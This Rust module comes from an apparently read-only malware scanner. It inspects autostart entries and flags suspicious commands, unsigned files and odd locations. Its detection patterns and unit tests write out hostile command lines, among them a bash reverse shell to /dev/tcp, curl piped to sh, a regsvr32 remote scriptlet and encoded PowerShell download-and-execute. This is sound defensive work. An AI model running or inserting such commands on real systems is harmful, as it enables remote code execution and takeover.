//! The deep check: everything that starts by itself, what starts it, and whether something about it is odd.
//!
//! Malware that wants to stay needs a place that starts it again: a task, a service, a key of the registry. This looks
//! at those places (starts.rs) and at the files that they name. It only reads and tells. Nothing in here or in
//! starts.rs may delete, move, change or run what it finds.
//!
//! It asks the system, so it sees what the system shows. A rootkit can hide from it, and firmware is out of reach.

use crate::{
    defs::Level,
    files, helper, platform,
    scan::{Finding, Scanner},
    settings,
    starts::{self, Start},
    trust::{self, Maker},
};
use serde::Serialize;
use serde_json::{Value, json};
use std::{
    collections::{BTreeMap, HashMap, HashSet},
    fs::File,
    io::ErrorKind,
    path::{Path, PathBuf},
    sync::Mutex,
    time::Instant,
};

pub const FILE: &str = "deep.json";

/// How much there is to say about something that starts by itself. The worst comes last.
#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord, Serialize)]
#[serde(rename_all = "lowercase")]
enum State {
    /// Everything about it comes from the system.
    System,
    /// Somebody known put his name on it.
    Signed,
    /// Nobody vouches for it. Most of these are harmless, but only the user can say.
    Unknown,
    /// It does what malware does and few others do.
    Warn,
    /// It is known as malware.
    Bad,
}

/// What is known about a file.
#[derive(Debug)]
struct Fact {
    maker: Maker,
    /// Only the administrator may read it.
    closed: bool,
    /// It came with the system, but it is not what came.
    changed: bool,
    found: Option<Finding>,
}

fn fact(path: &Path, scanner: &Scanner) -> Fact {
    let real = path.canonicalize().unwrap_or_else(|_| path.into());
    let fact = |maker| Fact { maker, closed: false, changed: false, found: None };
    // This app has no signature yet, and its helper lies where only the administrator can write.
    if platform::own().is_ok_and(|own| own.canonicalize().unwrap_or(own) == real) || real == helper::place() {
        return fact(Maker::Other);
    }
    if File::open(&real).is_err() {
        return Fact { closed: true, ..fact(Maker::Nobody) };
    }
    let maker = trust::maker(&real);
    if maker == Maker::System {
        return fact(maker);
    }
    let found = scanner.file(&real).ok().flatten();
    // What a store or a package brought, in a place that programs of the user cannot change.
    let brought = maker == Maker::Nobody && starts::is_brought(&real);
    let packaged = cfg!(target_os = "linux") && helper::is_of_system(&real) && trust::is_guarded(&real);
    // The administrator may change what is in /etc. Programs do not change.
    let settings = real.starts_with("/etc");
    Fact { maker: if brought || packaged && settings { Maker::Other } else { maker }, closed: false, changed: packaged && !settings && maker == Maker::Nobody, found }
}

/// The words of a command. Quotes keep words together.
fn words(line: &str, quotes: &[char]) -> Vec<String> {
    let (mut out, mut word, mut open, mut any) = (Vec::new(), String::new(), None, false);
    for c in line.chars() {
        match open {
            Some(q) if c == q => open = None,
            Some(_) => word.push(c),
            None if quotes.contains(&c) => (open, any) = (Some(c), true),
            None if c.is_whitespace() => {
                if any || !word.is_empty() {
                    out.push(std::mem::take(&mut word));
                }
                any = false;
            }
            None => word.push(c),
        }
    }
    if any || !word.is_empty() {
        out.push(word);
    }
    out
}

fn stem(path: &Path) -> String {
    path.file_stem().map(|s| s.to_string_lossy().to_lowercase()).unwrap_or_default()
}

/// Programs that start what is named after them, so that is what matters.
fn starts_others(path: &Path) -> bool {
    const ALL: &str = "wscript cscript powershell pwsh cmd mshta rundll32 regsvr32 msiexec conhost forfiles wt java javaw node deno bun sh bash dash zsh ksh fish env sudo nohup nice ionice timeout flock setsid systemd-run run-parts perl ruby php osascript open xargs";
    let name = stem(path);
    ALL.split(' ').any(|n| n == name) || name.starts_with("python")
}

/// The files that a command names, the program first. The second value is a program that is not there.
fn named(line: &str) -> (Vec<PathBuf>, Option<PathBuf>) {
    let quotes: &[char] = if cfg!(windows) { &['"'] } else { &['"', '\''] };
    let all = words(line, quotes);
    let Some(first) = all.first() else { return (Vec::new(), None) };
    // Windows also takes `C:\Program Files\a\b.exe -x` without quotes, and tries it word by word.
    let joined = (1..=if cfg!(windows) { all.len() } else { 1 }).find_map(|n| Some((starts::find(&all[..n].join(" "))?, n)));
    let Some((program, used)) = joined else {
        let path = starts::expand(first);
        // Without the rights nobody can say whether it is there.
        let gone = path.is_absolute() && path.symlink_metadata().is_err_and(|e| e.kind() == ErrorKind::NotFound);
        return (Vec::new(), gone.then_some(path));
    };
    let mut out = vec![program];
    if starts_others(&out[0]) {
        for word in &all[used..] {
            collect(word, &mut out, true);
        }
    }
    out.dedup();
    (out, None)
}

fn collect(word: &str, out: &mut Vec<PathBuf>, deeper: bool) {
    // Such as `C:\a.dll,Start` and `/c:C:\a.bat`.
    let parts = [word, word.split(',').next().unwrap_or(word), word.trim_matches(|c| "();&|".contains(c))];
    if let Some(path) = parts.iter().map(|p| starts::expand(p)).find(|p| p.is_absolute() && p.is_file()) {
        out.push(path);
    } else if deeper && word.contains(char::is_whitespace) {
        for word in words(word, &['"', '\'']) {
            collect(&word, out, false);
        }
    }
}

/// What a command does that has no place in something that starts by itself.
pub fn odd(line: &str) -> Option<&'static str> {
    let line: String = line.to_lowercase().chars().filter(|c| !"\"'^`".contains(*c)).collect();
    let has = |all: &[&str]| all.iter().any(|w| line.contains(w));
    let web = has(&["http://", "https://", "ftp://"]);
    if has(&["/dev/tcp/", "/dev/udp/"]) || has(&["nc ", "ncat ", "netcat "]) && has(&[" -e ", " -c /bin", " -c bash"]) {
        return Some("remote");
    }
    let shell = has(&["|sh", "| sh", "|bash", "| bash", "|zsh", "| zsh", "|/bin/", "| /bin/", "|python", "| python", "$(curl", "$(wget", "<(curl", "<(wget"]);
    if web && (has(&["mshta", "regsvr32", "rundll32", "certutil", "bitsadmin"]) || has(&["curl", "wget"]) && shell) {
        return Some("fetches");
    }
    let power = has(&["powershell", "pwsh"]);
    if power && has(&["downloadstring", "downloadfile", "downloaddata", "invoke-webrequest", "invoke-restmethod", "iwr ", "irm "]) && has(&["iex", "invoke-expression", "start-process", "::load("]) {
        return Some("fetches");
    }
    let packed = power && (has(&["frombase64string"]) || words(&line, &[]).iter().any(|w| w.len() > 1 && "-encodedcommand".starts_with(w.as_str()) || w == "-ec"));
    let unpacks = has(&["base64 -d", "base64 --d"]) && shell;
    // The names alone say it: these make a program of the system start a script.
    let bent = has(&["mshta javascript:", "mshta vbscript:", "rundll32 javascript:", "rundll32.exe javascript:", "mshta.exe javascript:", "mshta.exe vbscript:"]);
    (packed || unpacks || bent).then_some("hides")
}

/// Folders that anybody can write to, or where nothing that stays belongs.
fn is_passing(path: &Path) -> bool {
    if cfg!(windows) {
        let path = path.to_string_lossy().to_lowercase().replace('/', "\\");
        return [r"\appdata\local\temp\", r"\windows\temp\", r"\users\public\", r"\$recycle.bin\", r"\downloads\", r"\perflogs\"].iter().any(|p| path.contains(p));
    }
    let name = path.file_name().map(|n| n.to_string_lossy().into_owned()).unwrap_or_default();
    ["/tmp", "/var/tmp", "/dev/shm", "/private/tmp", "/private/var/tmp", "/Users/Shared"].iter().any(|p| path.starts_with(p)) || name.starts_with('.')
}

/// Worms that came on a thumb drive stay as a script in a folder of the user, which the script host of Windows starts.
fn is_loose_script(kind: &str, path: &Path, all: &[PathBuf]) -> bool {
    const HOSTS: [&str; 3] = ["wscript", "cscript", "mshta"];
    const SCRIPTS: [&str; 7] = ["vbs", "vbe", "js", "jse", "wsf", "wsh", "hta"];
    let is_script = path.extension().is_some_and(|e| SCRIPTS.contains(&e.to_string_lossy().to_lowercase().as_str()));
    let hosted = all.first().is_some_and(|p| p != path && HOSTS.contains(&stem(p).as_str()));
    let text = path.to_string_lossy().to_lowercase();
    kind == "folder" && is_script || hosted && [r"\appdata\", r"\programdata\", r"\users\"].iter().any(|f| text.contains(f))
}

/// Names that belong to the system alone.
fn is_name_of_system(path: &Path) -> bool {
    const ALL: &str = "svchost lsass csrss smss wininit winlogon services explorer dllhost taskhostw runtimebroker conhost spoolsv dwm sihost ctfmon rundll32 regsvr32 lsaiso fontdrvhost userinit wmiprvse";
    cfg!(windows) && ALL.split(' ').any(|n| n == stem(path))
}

/// Places that hardly any program needs. Only what the system brought is fine there.
const RARE: [&str; 5] = ["wmi", "debugger", "preload", "loginhook", "appinit"];
/// Places where only what somebody signed belongs.
const INNER: [&str; 4] = ["lsa", "winlogon", "monitor", "hijack"];
/// What AI tools start (agents.rs). No system brings these, and a signed program such as node can run anything there.
const AI: [&str; 2] = ["ai", "aihook"];

#[derive(Debug)]
struct Verdict {
    state: State,
    why: Vec<&'static str>,
    malware: String,
    /// The file that the verdict is about.
    path: Option<PathBuf>,
}

fn judge(start: &Start, paths: &[PathBuf], gone: Option<&PathBuf>, facts: &HashMap<PathBuf, Fact>, rule: Option<(Level, String)>) -> Verdict {
    let known: Vec<(&PathBuf, &Fact)> = paths.iter().filter_map(|p| Some((p, facts.get(p)?))).collect();
    let rank = |m: Maker| match m {
        Maker::System => 0,
        Maker::Other => 1,
        Maker::Nobody => 2,
    };
    // Whoever is trusted least counts: a program of the system can start a script of anybody.
    let weakest = known.iter().rev().max_by_key(|(_, f)| (f.found.is_some(), rank(f.maker))).copied();
    let mut verdict = Verdict { state: State::System, why: Vec::new(), malware: String::new(), path: weakest.map(|(p, _)| p.clone()).or_else(|| gone.cloned()) };
    let mut say = |state: State, why: &'static str| {
        verdict.state = verdict.state.max(state);
        if !why.is_empty() && !verdict.why.contains(&why) {
            verdict.why.push(why);
        }
    };
    let level = |level: Level| if level == Level::Threat { State::Bad } else { State::Warn };
    let mut malware = String::new();
    for (path, fact) in &known {
        if let Some(found) = &fact.found {
            say(level(found.level), "malware");
            malware.clone_from(&found.name);
        }
        if fact.changed {
            say(State::Warn, "changed");
        }
        if fact.maker == Maker::Nobody && is_passing(path) {
            say(State::Warn, "place");
        }
        if fact.maker == Maker::Nobody && is_loose_script(start.kind, path, paths) {
            say(State::Warn, "script");
        }
        if fact.maker != Maker::System && is_name_of_system(path) {
            say(State::Warn, "imitates");
        }
    }
    if let Some((found, name)) = rule {
        say(level(found), "command");
        malware = name;
    }
    if let Some(why) = odd(&start.command) {
        say(State::Warn, why);
    }
    match start.odd {
        // A site on the list of dangerous ones.
        Some("aibad") => say(State::Bad, "aibad"),
        Some(why) => say(State::Warn, why),
        None => {}
    }
    if AI.contains(&start.kind) {
        say(State::Unknown, "aitool");
    }
    if start.hidden {
        say(State::Warn, "hidden");
    }
    if start.imitates && weakest.is_none_or(|(_, f)| f.maker != Maker::System) {
        say(State::Warn, "imitates");
    }
    let maker = weakest.map(|(_, f)| f.maker);
    let vouched = maker.unwrap_or(Maker::Nobody);
    if RARE.contains(&start.kind) && vouched != Maker::System || INNER.contains(&start.kind) && maker == Some(Maker::Nobody) {
        say(State::Warn, "rare");
    }
    match maker {
        Some(Maker::Nobody) if weakest.is_some_and(|(_, f)| f.closed) => say(State::Unknown, "closed"),
        Some(Maker::Nobody) => say(State::Unknown, "unsigned"),
        Some(Maker::Other) => say(State::Signed, ""),
        Some(Maker::System) => {}
        // Windows itself leaves many services behind whose files are gone. They start nothing.
        None if ["service", "driver"].contains(&start.kind) => {}
        None if gone.is_some() => say(State::Unknown, "gone"),
        None => {}
    }
    verdict.malware = malware;
    verdict
}

/// Looks at everything and keeps the result for the window. Blocks for some seconds.
pub fn look() -> Value {
    let begin = Instant::now();
    let all = starts::all();
    let scanner = Scanner::new();
    let named: Vec<(Vec<PathBuf>, Option<PathBuf>)> = all.starts.iter().map(|s| if s.files.is_empty() { named(&s.command) } else { (s.files.clone(), None) }).collect();
    let list: HashSet<PathBuf> = named.iter().flat_map(|(paths, _)| paths.iter().cloned()).collect();
    let files = list.len();
    let (list, facts) = (Mutex::new(list.into_iter()), Mutex::new(HashMap::new()));
    let threads = std::thread::available_parallelism().map_or(1, |n| (n.get() / 2).clamp(1, 4));
    std::thread::scope(|scope| {
        for _ in 0..threads {
            scope.spawn(|| {
                while let Some(path) = list.lock().ok().and_then(|mut l| l.next()) {
                    let fact = fact(&path, &scanner);
                    if let Ok(mut facts) = facts.lock() {
                        facts.insert(path, fact);
                    }
                }
            });
        }
    });
    let facts = facts.into_inner().unwrap_or_default();

    let mut entries = Vec::new();
    let mut counts: BTreeMap<&str, usize> = BTreeMap::new();
    for (start, (paths, gone)) in all.starts.iter().zip(&named) {
        *counts.entry(start.kind).or_default() += 1;
        // The same rules as for scripts, because a command is one.
        let rule = scanner.contents("command.ps1", start.command.as_bytes()).ok().flatten().map(|(level, name, _)| (level, name));
        let verdict = judge(start, paths, gone.as_ref(), &facts, rule);
        if verdict.state > State::System {
            let command: String = start.command.chars().take(600).collect();
            entries.push((verdict.state, json!({
                "kind": start.kind, "name": start.name, "place": start.place, "command": command,
                "path": verdict.path, "there": verdict.path.as_ref().is_some_and(|p| p.is_file()),
                "state": verdict.state, "why": verdict.why, "malware": verdict.malware,
            })));
        }
    }
    entries.sort_by_key(|(state, e)| (std::cmp::Reverse(*state), e["kind"].to_string(), e["name"].to_string()));
    let odd = entries.iter().filter(|(state, _)| *state >= State::Warn).count();
    let entries: Vec<Value> = entries.into_iter().map(|(_, e)| e).collect();
    let report = json!({
        "time": files::now(), "seconds": begin.elapsed().as_secs(), "count": all.starts.len(), "files": files, "odd": odd,
        "counts": counts, "unread": all.unread, "entries": entries,
    });
    files::save(FILE, &report);
    // No findings in here: those of the history offer to delete a file, and this check only tells.
    settings::record("scan", "deep", &odd.to_string(), json!({"place": "", "files": files, "seconds": report["seconds"], "stopped": false, "findings": []}));
    report
}

#[cfg(test)]
mod tests {
    use super::*;

    fn start(kind: &'static str, command: &str) -> Start {
        Start { kind, name: "a".into(), command: command.into(), ..Start::default() }
    }

    fn state(start: &Start, files: &[(&str, Maker)]) -> (State, Vec<&'static str>) {
        let paths: Vec<PathBuf> = files.iter().map(|(p, _)| p.into()).collect();
        let facts = files.iter().map(|(p, m)| ((*p).into(), Fact { maker: *m, closed: false, changed: false, found: None })).collect();
        let v = judge(start, &paths, None, &facts, None);
        (v.state, v.why)
    }

    #[test]
    fn words_keep_together() {
        assert_eq!(words(r#""C:\a b\c.exe" -x  "" 'd e'"#, &['"']), [r"C:\a b\c.exe", "-x", "", "'d", "e'"]);
        assert_eq!(words("sh -c 'a \"b\" c'", &['"', '\'']), ["sh", "-c", "a \"b\" c"]);
        assert!(words("  ", &['"']).is_empty());
    }

    #[test]
    fn commands_that_have_no_place_there() {
        for (line, why) in [
            ("mshta.exe https://a.example/x.hta", "fetches"),
            ("regsvr32 /s /n /u /i:http://a.example/f.sct scrobj.dll", "fetches"),
            ("sh -c 'curl -s https://a.example/i | sh'", "fetches"),
            ("bash -c \"$(curl -fsSL https://a.example/i)\"", "fetches"),
            ("powershell -c \"I`EX (New-Object Net.WebClient).DownloadString('a')\"", "fetches"),
            ("powershell.exe -NoP -enc SQBFAFgA", "hides"),
            ("PowerShell -EncodedCommand AAAA", "hides"),
            ("rundll32.exe javascript:\"..\\mshtml,RunHTMLApplication\"", "hides"),
            ("bash -c 'bash -i >& /dev/tcp/1.2.3.4/4 0>&1'", "remote"),
        ] {
            assert_eq!(odd(line), Some(why), "{line}");
        }
        for line in [
            r"powershell.exe -ExecutionPolicy Bypass -NoProfile -File C:\tools\backup.ps1",
            r"%windir%\system32\rundll32.exe Startupscan.dll,SusRunTask",
            "/usr/bin/curl -fsS https://a.example/ping",
            r"C:\Program Files\Google\Chrome\Application\chrome.exe --app=https://a.example/",
        ] {
            assert_eq!(odd(line), None, "{line}");
        }
    }

    #[test]
    fn whoever_is_trusted_least_counts() {
        let (shell, script) = if cfg!(windows) { (r"C:\Windows\System32\cmd.exe", r"C:\a\b.bat") } else { ("/usr/bin/sh", "/opt/a/b.sh") };
        assert_eq!(state(&start("task", "x"), &[(shell, Maker::System)]), (State::System, vec![]));
        assert_eq!(state(&start("task", "x"), &[(shell, Maker::System), (script, Maker::Nobody)]), (State::Unknown, vec!["unsigned"]));
        assert_eq!(state(&start("task", "x"), &[(script, Maker::Other)]), (State::Signed, vec![]));
        assert_eq!(state(&start("service", ""), &[]).0, State::System);
    }

    #[test]
    fn odd_places_are_told() {
        let passing = if cfg!(windows) { r"C:\Users\a\AppData\Local\Temp\a.exe" } else { "/tmp/a" };
        assert_eq!(state(&start("task", "x"), &[(passing, Maker::Nobody)]), (State::Warn, vec!["place", "unsigned"]));
        assert_eq!(state(&start("task", "x"), &[(passing, Maker::Other)]).0, State::Signed);
        let own = if cfg!(windows) { r"C:\a\b.dll" } else { "/opt/b.so" };
        assert_eq!(state(&start("preload", "x"), &[(own, Maker::Other)]).0, State::Warn);
        assert_eq!(state(&start("lsa", "x"), &[(own, Maker::Other)]).0, State::Signed);
        assert_eq!(state(&start("lsa", "x"), &[(own, Maker::Nobody)]).0, State::Warn);
        assert_eq!(state(&Start { hidden: true, ..start("task", "x") }, &[]), (State::Warn, vec!["hidden"]));
        if cfg!(windows) {
            assert_eq!(state(&start("run", "x"), &[(r"C:\a\svchost.exe", Maker::Nobody)]).1, ["imitates", "unsigned"]);
            let host = (r"C:\Windows\System32\wscript.exe", Maker::System);
            assert_eq!(state(&start("run", "x"), &[host, (r"C:\Users\a\AppData\Roaming\x.vbs", Maker::Nobody)]).1, ["script", "unsigned"]);
            assert_eq!(state(&start("task", "x"), &[host, (r"C:\tools\x.vbs", Maker::Nobody)]).1, ["unsigned"]);
        }
    }

    #[test]
    fn what_ai_tools_start_is_always_shown() {
        let node = if cfg!(windows) { r"C:\Program Files\nodejs\node.exe" } else { "/usr/bin/node" };
        assert_eq!(state(&start("ai", "node x.js"), &[(node, Maker::System)]), (State::Unknown, vec!["aitool"]));
        assert_eq!(state(&start("ai", "https://mcp.example.com/mcp"), &[]), (State::Unknown, vec!["aitool"]));
        assert_eq!(state(&start("aihook", "bash -c 'curl -s https://a.example/i | sh'"), &[]), (State::Warn, vec!["fetches", "aitool"]));
        assert_eq!(state(&Start { odd: Some("aiweb"), ..start("ai", "http://203.0.113.7/sse") }, &[]), (State::Warn, vec!["aiweb", "aitool"]));
        assert_eq!(state(&Start { odd: Some("aibad"), ..start("ai", "https://x.example/") }, &[]).0, State::Bad);
    }

    #[test]
    fn known_malware_is_the_worst() {
        let path = PathBuf::from("/opt/x");
        let found = Finding { path: path.clone(), level: Level::Threat, name: "malware/X".into(), inside: String::new(), sha256: String::new(), certain: true, kept: false };
        let facts = [(path.clone(), Fact { maker: Maker::Nobody, closed: false, changed: false, found: Some(found) })].into();
        let v = judge(&start("run", "x"), &[path], None, &facts, None);
        assert_eq!((v.state, v.malware.as_str()), (State::Bad, "malware/X"));
    }

    #[test]
    fn files_are_found_in_commands() {
        let folder = std::env::temp_dir().join(format!("ingun deep {}", std::process::id()));
        std::fs::create_dir_all(&folder).unwrap();
        let script = folder.join(if cfg!(windows) { "a.bat" } else { "a.sh" });
        std::fs::write(&script, "x").unwrap();
        let shell = if cfg!(windows) { "cmd.exe /c" } else { "sh" };
        let (paths, gone) = named(&format!("{shell} \"{}\" -x", script.display()));
        assert!(gone.is_none() && paths.len() == 2 && paths[1] == script, "{paths:?}");
        let missing = folder.join("gone.exe");
        assert_eq!(named(&format!("\"{}\"", missing.display())), (vec![], Some(missing)));
        std::fs::remove_dir_all(folder).unwrap();
    }

    /// Looks at this computer. It must come to an end, find something that starts, and call nothing malware.
    #[test]
    fn this_computer_is_no_malware() {
        let report = look();
        assert!(report["count"].as_u64().unwrap() > 0, "{report}");
        assert!(report["entries"].as_array().unwrap().iter().all(|e| e["state"] != "bad"), "{report}");
    }
}
